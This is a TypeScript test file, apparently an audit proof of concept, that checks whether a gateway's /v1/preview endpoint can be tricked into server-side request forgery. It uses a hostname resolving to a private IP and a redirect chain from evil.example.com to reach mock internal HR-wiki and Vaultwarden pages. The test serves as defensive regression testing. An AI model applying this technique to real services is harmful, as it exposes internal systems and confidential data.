// F6 PoC: /v1/preview SSRF — public hostname -> private IP is not caught.
//
// Runs inside a container started with:
//   --add-host wiki.corp.example.com:127.0.0.1   (the attacker's DNS record)
//   --add-host evil.example.com:127.0.0.1        (redirect-chain entry point)
//   -e NODE_EXTRA_CA_CERTS=/poc/certs/ca.pem
//
// The container's own TLS server on :443 stands in for the internal host the
// record points at. The gateway is built WITHOUT config.web, so preview.ts
// fetches with the real global fetch — real resolution, real TLS, no injection.
//
// Pre-fix expectation:  /v1/preview?url=https://wiki.corp.example.com/  -> 200
//                       with the internal page's title leaked.
// Post-fix expectation: the resolved-IP guard rejects 127.0.0.1 -> 502/400.
import { test, expect } from "bun:test";
import { exportJWK, generateKeyPair, SignJWT } from "jose";
import { MemoryInvites, MemoryQuota } from "./quota";
import { gateway } from "./index";

const projectId = "friday-local";
const issuer = `https://securetoken.google.com/${projectId}`;
const keys = await generateKeyPair("RS256");
const jwk = { ...await exportJWK(keys.publicKey), kid: "local", alg: "RS256" };

const jwks = Bun.serve({
  hostname: "127.0.0.1",
  port: 0,
  fetch: () => Response.json({ keys: [jwk] }),
});

const internal = Bun.serve({
  hostname: "0.0.0.0",
  port: 443,
  tls: { cert: Bun.file("/poc/certs/leaf.pem"), key: Bun.file("/poc/certs/leaf-key.pem") },
  fetch(request) {
    const host = request.headers.get("host") ?? "";
    if (host.startsWith("evil.example.com")) {
      return new Response(null, { status: 302, headers: { location: "https://wiki.corp.example.com/" } });
    }
    if (host.startsWith("vault.corp.example.com")) {
      return new Response(`<html><head><title>Vaultwarden — admin panel</title>
        <meta property="og:site_name" content="Vaultwarden"></head></html>`,
        { headers: { "content-type": "text/html; charset=utf-8" } });
    }
    return new Response(`<html><head><title>CorpWiki — HR confidential</title>
      <meta property="og:site_name" content="CorpWiki">
      <meta name="description" content="Internal HR wiki, rev 10.4.0.7"></head></html>`,
      { headers: { "content-type": "text/html; charset=utf-8" } });
  },
});

function sign(subject: string) {
  const now = Math.floor(Date.now() / 1000);
  return new SignJWT({ auth_time: now, email: `${subject}@example.com`, email_verified: true })
    .setProtectedHeader({ alg: "RS256", kid: "local" })
    .setIssuedAt(now)
    .setIssuer(issuer)
    .setAudience(projectId)
    .setSubject(subject)
    .setExpirationTime(now + 3600)
    .sign(keys.privateKey);
}

const gw = Bun.serve({
  hostname: "127.0.0.1",
  port: 0,
  ...gateway({
    firebase: { apiKey: "public-test-value", authDomain: "test.firebaseapp.com", projectId },
    jwksURL: new URL("/jwks", jwks.url),
    limits: { invite: 2, email: 2, emailCaller: 10, preview: 6, relay: 20 },
    // no `web` -> config.web ?? fetch -> the REAL global fetch
    budget: 1000,
    codingBudget: 6000,
    quota: new MemoryQuota(),
    invites: new MemoryInvites(),
    owners: new Set(["preview-user@example.com"]),
    apiKey: "test-value",
  } as never),
});

const token = await sign("preview-user");
const ask = (target: string) => fetch(new URL(`/v1/preview?url=${encodeURIComponent(target)}`, gw.url), {
  headers: { Authorization: `Bearer ${token}` },
});

test("F6 PoC: preview SSRF via public name resolving to a private IP", async () => {
  const direct = await fetch("https://wiki.corp.example.com/");
  const directText = await direct.text();
  console.log(`sanity direct fetch: ${direct.status} title-leak=${directText.includes("HR confidential")}`);

  const vuln = await ask("https://wiki.corp.example.com/");
  const vulnBody = await vuln.json();
  console.log(`F6 direct:  ${vuln.status} ${JSON.stringify(vulnBody)}`);

  const chain = await ask("https://evil.example.com/");
  const chainBody = await chain.json();
  console.log(`F6 chain:   ${chain.status} ${JSON.stringify(chainBody)}`);

  const leaked = JSON.stringify(vulnBody).includes("HR confidential") || JSON.stringify(chainBody).includes("HR confidential");
  console.log(`F6 verdict: ${leaked ? "VULNERABLE (internal title returned through /v1/preview)" : "BLOCKED (no internal content returned)"}`);

  expect(leaked).toBe(false);

  jwks.stop(true);
  internal.stop(true);
  gw.stop(true);
});